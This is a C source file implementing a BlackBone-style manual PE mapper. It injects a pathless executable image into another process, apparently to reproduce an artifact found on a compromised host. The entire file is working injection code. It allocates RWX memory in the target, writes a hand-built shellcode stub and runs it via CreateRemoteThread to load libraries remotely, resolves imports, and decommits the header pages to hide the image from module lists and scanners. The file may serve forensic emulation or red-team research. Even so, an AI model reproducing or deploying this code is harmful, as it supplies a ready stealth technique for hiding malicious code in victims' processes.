/*
 * mapper.c — BlackBone-style manual PE mapper (pathless image injection).
 *
 * The recovered ARTIC host contained a manually mapped executable image at
 * 0x180000000: MEM_PRIVATE, PAGE_EXECUTE_READWRITE, no file path, not in the
 * PEB module list, with relocations applied and imports resolved. We
 * reproduce exactly that: allocate at the preferred base, copy sections,
 * apply base relocations and imports, and leave the header pages decommitted.
 */
#include <windows.h>
#include <psapi.h>
#include <stdio.h>
#include <string.h>
#include "mapper.h"

static uint8_t* read_whole_file(const wchar_t* path, size_t* out_size) {
    HANDLE h = CreateFileW(path, GENERIC_READ, FILE_SHARE_READ, NULL,
                           OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (h == INVALID_HANDLE_VALUE)
        return NULL;
    DWORD hi = 0;
    DWORD lo = GetFileSize(h, &hi);
    if (lo == INVALID_FILE_SIZE || hi != 0) {
        CloseHandle(h);
        return NULL;
    }
    uint8_t* buf = (uint8_t*)HeapAlloc(GetProcessHeap(), 0, lo);
    if (!buf) { CloseHandle(h); return NULL; }
    DWORD got = 0;
    if (!ReadFile(h, buf, lo, &got, NULL) || got != lo) {
        HeapFree(GetProcessHeap(), 0, buf);
        CloseHandle(h);
        return NULL;
    }
    CloseHandle(h);
    *out_size = lo;
    return buf;
}

/* apply IMAGE_BASE_RELOCATION (DIR64 entries) for base delta */
static int apply_relocations(uint8_t* image, size_t image_size, uint64_t delta) {
    IMAGE_DOS_HEADER* dos = (IMAGE_DOS_HEADER*)image;
    IMAGE_NT_HEADERS* nt = (IMAGE_NT_HEADERS*)(image + dos->e_lfanew);
    DWORD reloc_rva = nt->OptionalHeader.
        DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC].VirtualAddress;
    DWORD reloc_size = nt->OptionalHeader.
        DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC].Size;
    if (!reloc_rva || !reloc_size)
        return 0; /* nothing to relocate */
    if (reloc_rva + reloc_size > image_size)
        return -1;
    uint8_t* end = image + reloc_rva + reloc_size;
    uint8_t* p = image + reloc_rva;
    while (p + sizeof(IMAGE_BASE_RELOCATION) <= end) {
        IMAGE_BASE_RELOCATION* blk = (IMAGE_BASE_RELOCATION*)p;
        if (blk->SizeOfBlock == 0)
            break;
        if (p + blk->SizeOfBlock > end)
            return -1;
        WORD* entries = (WORD*)(p + sizeof(IMAGE_BASE_RELOCATION));
        unsigned count = (blk->SizeOfBlock - sizeof(IMAGE_BASE_RELOCATION)) / 2;
        for (unsigned i = 0; i < count; i++) {
            WORD type = entries[i] >> 12;
            WORD offs = entries[i] & 0xFFF;
            if (type == IMAGE_REL_BASED_DIR64) {
                DWORD rva = blk->VirtualAddress + offs;
                if (rva + 8 <= image_size)
                    *(uint64_t*)(image + rva) += delta;
            }
            /* other types: not needed for our x64 payload */
        }
        p += blk->SizeOfBlock;
    }
    return 0;
}

static uint64_t remote_module_base(HANDLE host, const wchar_t* want) {
    HMODULE modules[512];
    DWORD needed = 0;
    if (!EnumProcessModules(host, modules, sizeof(modules), &needed)) {
        printf("[mapper] EnumProcessModules failed err=%lu\n", GetLastError());
        return 0;
    }
    wchar_t name[MAX_PATH];
    for (DWORD i = 0; i < needed / sizeof(HMODULE); i++) {
        if (GetModuleBaseNameW(host, modules[i], name, MAX_PATH) &&
            _wcsicmp(name, want) == 0)
            return (uint64_t)modules[i];
    }
    return 0;
}

static uint64_t remote_load_library(HANDLE host, const wchar_t* path) {
    HMODULE local_k32 = GetModuleHandleW(L"kernel32.dll");
    FARPROC load = GetProcAddress(local_k32, "LoadLibraryW");
    if (!load) return 0;
    uint64_t load_address = (uint64_t)load;

    LPVOID remote = VirtualAllocEx(host, NULL, 0x1000,
                                   MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!remote) return 0;
    uint64_t base = (uint64_t)remote;
    uint64_t path_va = base + 0x100;
    uint64_t out_va = base + 0x200;
    uint8_t stub[42] = { 0x48, 0x83, 0xEC, 0x28, 0x48, 0xB9 };
    memcpy(stub + 6, &path_va, 8);
    stub[14] = 0x48; stub[15] = 0xB8;
    memcpy(stub + 16, &load_address, 8);
    stub[24] = 0x48; stub[25] = 0xFF; stub[26] = 0xD0;
    stub[27] = 0x48; stub[28] = 0x83; stub[29] = 0xC4; stub[30] = 0x28;
    stub[31] = 0x48; stub[32] = 0xA3;
    memcpy(stub + 33, &out_va, 8);
    stub[41] = 0xC3;
    if (!WriteProcessMemory(host, remote, stub, sizeof(stub), NULL) ||
        !WriteProcessMemory(host, (LPVOID)path_va, path,
                            (wcslen(path) + 1) * sizeof(wchar_t), NULL)) {
        VirtualFreeEx(host, remote, 0, MEM_RELEASE);
        return 0;
    }
    HANDLE thread = CreateRemoteThread(host, NULL, 0,
                                       (LPTHREAD_START_ROUTINE)remote,
                                       NULL, 0, NULL);
    if (thread) {
        WaitForSingleObject(thread, 10000);
        CloseHandle(thread);
    }
    uint64_t remote_mod = 0;
    ReadProcessMemory(host, (LPCVOID)out_va, &remote_mod,
                      sizeof(remote_mod), NULL);
    VirtualFreeEx(host, remote, 0, MEM_RELEASE);
    return remote_mod;
}

static DWORD import_rva_to_offset(IMAGE_NT_HEADERS* nt, DWORD rva) {
    IMAGE_SECTION_HEADER* sec = IMAGE_FIRST_SECTION(nt);
    for (unsigned i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        DWORD span = max(sec[i].Misc.VirtualSize, sec[i].SizeOfRawData);
        if (rva >= sec[i].VirtualAddress &&
            rva < sec[i].VirtualAddress + span)
            return sec[i].PointerToRawData + (rva - sec[i].VirtualAddress);
    }
    return rva;
}

static int apply_imports(HANDLE host, uint8_t* image, size_t image_size,
                         uint64_t base) {
    IMAGE_DOS_HEADER* dos = (IMAGE_DOS_HEADER*)image;
    IMAGE_NT_HEADERS* nt = (IMAGE_NT_HEADERS*)(image + dos->e_lfanew);
    DWORD rva = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT].VirtualAddress;
    if (!rva) return 0;

    IMAGE_IMPORT_DESCRIPTOR* desc =
        (IMAGE_IMPORT_DESCRIPTOR*)(image + import_rva_to_offset(nt, rva));
    for (DWORD d = 0; desc[d].Name; d++) {
        if ((uint8_t*)(desc + d + 1) > image + image_size)
            return -1;
        const char* dll = (const char*)(image + import_rva_to_offset(nt, desc[d].Name));
        printf("[mapper] resolving imports from %s\n", dll);
        HMODULE mod = LoadLibraryA(dll);
        if (!mod) {
            printf("[mapper] LoadLibraryA(%s) failed (err=%lu)\n", dll, GetLastError());
            return -1;
        }
        DWORD lookup_rva = desc[d].OriginalFirstThunk ?
                           desc[d].OriginalFirstThunk : desc[d].FirstThunk;
        uint64_t* lookup = (uint64_t*)(image + import_rva_to_offset(nt, lookup_rva));
        for (DWORD i = 0; lookup[i]; i++) {
            if ((uint8_t*)(lookup + i + 1) > image + image_size)
                return -1;
            FARPROC fn = NULL;
            if (lookup[i] & IMAGE_ORDINAL_FLAG64) {
                fn = GetProcAddress(mod, (LPCSTR)(lookup[i] & 0xFFFF));
            } else {
                IMAGE_IMPORT_BY_NAME* ibn =
                    (IMAGE_IMPORT_BY_NAME*)(image + import_rva_to_offset(nt, (DWORD)lookup[i]));
                if ((uint8_t*)ibn > image + image_size)
                    return -1;
                fn = GetProcAddress(mod, ibn->Name);
            }
            if (!fn) {
                printf("[mapper] import %u from %s not found (err=%lu)\n",
                       i, dll, GetLastError());
                return -1;
            }
            MEMORY_BASIC_INFORMATION mbi;
            memset(&mbi, 0, sizeof(mbi));
            wchar_t module_path[MAX_PATH];
            if (!VirtualQuery(fn, &mbi, sizeof(mbi)) ||
                !GetMappedFileNameW(GetCurrentProcess(), fn,
                                    module_path, MAX_PATH))
                return -1;
            const wchar_t* actual_name = wcsrchr(module_path, L'\\');
            actual_name = actual_name ? actual_name + 1 : module_path;
            uint64_t remote_mod = remote_module_base(host, actual_name);
            if (!remote_mod)
                remote_mod = remote_load_library(host, actual_name);
            if (!remote_mod) {
                printf("[mapper] remote load %ls failed for import %u\n",
                       actual_name, i);
                return -1;
            }
            uint64_t address = remote_mod +
                               ((uint64_t)fn - (uint64_t)mbi.AllocationBase);
            SIZE_T written = 0;
            if (!WriteProcessMemory(host,
                                    (LPVOID)(base + desc[d].FirstThunk + i * 8),
                                    &address, sizeof(address), &written) ||
                written != sizeof(address))
                return -1;
        }
    }
    return 0;
}

int robrun_manual_map_memory(HANDLE host, const uint8_t* image_bytes,
                             size_t file_size, robrun_mapped_image* out) {
    memset(out, 0, sizeof(*out));
    if (!image_bytes || file_size < sizeof(IMAGE_DOS_HEADER)) {
        printf("[mapper] invalid in-memory image buffer\n");
        return 1;
    }
    uint8_t* image = (uint8_t*)HeapAlloc(GetProcessHeap(), 0, file_size);
    if (!image) {
        printf("[mapper] HeapAlloc(%zu) failed\n", file_size);
        return 1;
    }
    memcpy(image, image_bytes, file_size);

    IMAGE_DOS_HEADER* dos = (IMAGE_DOS_HEADER*)image;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) {
        printf("[mapper] bad MZ\n");
        SecureZeroMemory(image, file_size);
        HeapFree(GetProcessHeap(), 0, image);
        return 1;
    }
    IMAGE_NT_HEADERS* nt = (IMAGE_NT_HEADERS*)(image + dos->e_lfanew);
    if ((size_t)dos->e_lfanew + sizeof(IMAGE_NT_HEADERS) > file_size ||
        nt->Signature != IMAGE_NT_SIGNATURE ||
        nt->OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC) {
        printf("[mapper] bad PE (need PE32+)\n");
        SecureZeroMemory(image, file_size);
        HeapFree(GetProcessHeap(), 0, image);
        return 1;
    }
    DWORD size_of_image = nt->OptionalHeader.SizeOfImage;
    DWORD size_of_headers = nt->OptionalHeader.SizeOfHeaders;
    uint64_t preferred = nt->OptionalHeader.ImageBase;
    out->entry_rva = nt->OptionalHeader.AddressOfEntryPoint;

    /* find the ".params" section RVA */
    IMAGE_SECTION_HEADER* sec = IMAGE_FIRST_SECTION(nt);
    for (unsigned i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        if (memcmp(sec[i].Name, ".params", 8) == 0) {
            out->params_rva = sec[i].VirtualAddress;
            break;
        }
    }

    /* 1. allocate at the preferred base (0x180000000), like ARTIC's host */
    uint64_t base = preferred;
    LPVOID remote = VirtualAllocEx(host, (LPVOID)preferred, size_of_image,
                                   MEM_RESERVE | MEM_COMMIT,
                                   PAGE_EXECUTE_READWRITE);
    if (!remote) {
        /* fall back to any base + relocations */
        remote = VirtualAllocEx(host, NULL, size_of_image,
                                MEM_RESERVE | MEM_COMMIT,
                                PAGE_EXECUTE_READWRITE);
        if (!remote) {
            printf("[mapper] VirtualAllocEx failed (err=%lu)\n", GetLastError());
            SecureZeroMemory(image, file_size);
            HeapFree(GetProcessHeap(), 0, image);
            return 1;
        }
        base = (uint64_t)remote;
    }
    out->remote_base = base;

    if (base != preferred) {
        if (apply_relocations(image, file_size, base - preferred) != 0) {
            printf("[mapper] relocation failed\n");
            VirtualFreeEx(host, remote, 0, MEM_RELEASE);
            SecureZeroMemory(image, file_size);
            HeapFree(GetProcessHeap(), 0, image);
            return 1;
        }
        printf("[mapper] relocations applied (base %p != preferred %p)\n",
               (void*)base, (void*)preferred);
    }

    /* 2. write sections only; the remote header span is decommitted below */
    SIZE_T written = 0;
    for (unsigned i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        DWORD va = sec[i].VirtualAddress;
        DWORD raw = sec[i].PointerToRawData;
        DWORD rawsz = sec[i].SizeOfRawData;
        if (rawsz == 0)
            continue;
        if (raw + rawsz > file_size) {
            printf("[mapper] section %u out of file bounds\n", i);
            VirtualFreeEx(host, remote, 0, MEM_RELEASE);
            SecureZeroMemory(image, file_size);
            HeapFree(GetProcessHeap(), 0, image);
            return 1;
        }
        if (!WriteProcessMemory(host, (LPVOID)(base + va), image + raw,
                                rawsz, &written) || written != rawsz) {
            printf("[mapper] section %u write failed (err=%lu)\n", i, GetLastError());
            VirtualFreeEx(host, remote, 0, MEM_RELEASE);
            SecureZeroMemory(image, file_size);
            HeapFree(GetProcessHeap(), 0, image);
            return 1;
        }
    }

    if (apply_imports(host, image, file_size, base) != 0) {
        printf("[mapper] import resolution failed\n");
        VirtualFreeEx(host, remote, 0, MEM_RELEASE);
        SecureZeroMemory(image, file_size);
        HeapFree(GetProcessHeap(), 0, image);
        return 1;
    }

    DWORD header_span = (size_of_headers + 0xFFF) & ~0xFFFu;
    if (header_span == 0) header_span = 0x1000;
    if (!VirtualFreeEx(host, remote, header_span, MEM_DECOMMIT)) {
        printf("[mapper] header decommit failed (err=%lu)\n", GetLastError());
        VirtualFreeEx(host, remote, 0, MEM_RELEASE);
        SecureZeroMemory(image, file_size);
        HeapFree(GetProcessHeap(), 0, image);
        return 1;
    }

    out->image = image;
    out->image_size = file_size;
    printf("[mapper] image mapped at 0x%llX (size 0x%X, entry RVA 0x%X, params RVA 0x%X)\n",
           (unsigned long long)base, size_of_image, out->entry_rva, out->params_rva);
    return 0;
}

int robrun_manual_map(HANDLE host, const wchar_t* image_path,
                      robrun_mapped_image* out) {
    memset(out, 0, sizeof(*out));
    size_t file_size = 0;
    uint8_t* image = read_whole_file(image_path, &file_size);
    if (!image) {
        printf("[mapper] cannot read %ls (err=%lu)\n", image_path, GetLastError());
        return 1;
    }
    int rc = robrun_manual_map_memory(host, image, file_size, out);
    SecureZeroMemory(image, file_size);
    HeapFree(GetProcessHeap(), 0, image);
    return rc;
}

int robrun_write_params(HANDLE host, const robrun_mapped_image* img,
                        const robrun_params* prm) {
    if (img->params_rva == 0) {
        printf("[mapper] image has no .params section\n");
        return 1;
    }
    SIZE_T written = 0;
    if (!WriteProcessMemory(host, (LPVOID)(img->remote_base + img->params_rva),
                            prm, sizeof(*prm), &written) ||
        written != sizeof(*prm)) {
        printf("[mapper] params write failed (err=%lu)\n", GetLastError());
        return 1;
    }
    return 0;
}

void robrun_unload_local(robrun_mapped_image* img) {
    if (img->image) {
        if (img->image_size)
            SecureZeroMemory(img->image, img->image_size);
        HeapFree(GetProcessHeap(), 0, img->image);
        img->image = NULL;
        img->image_size = 0;
    }
}
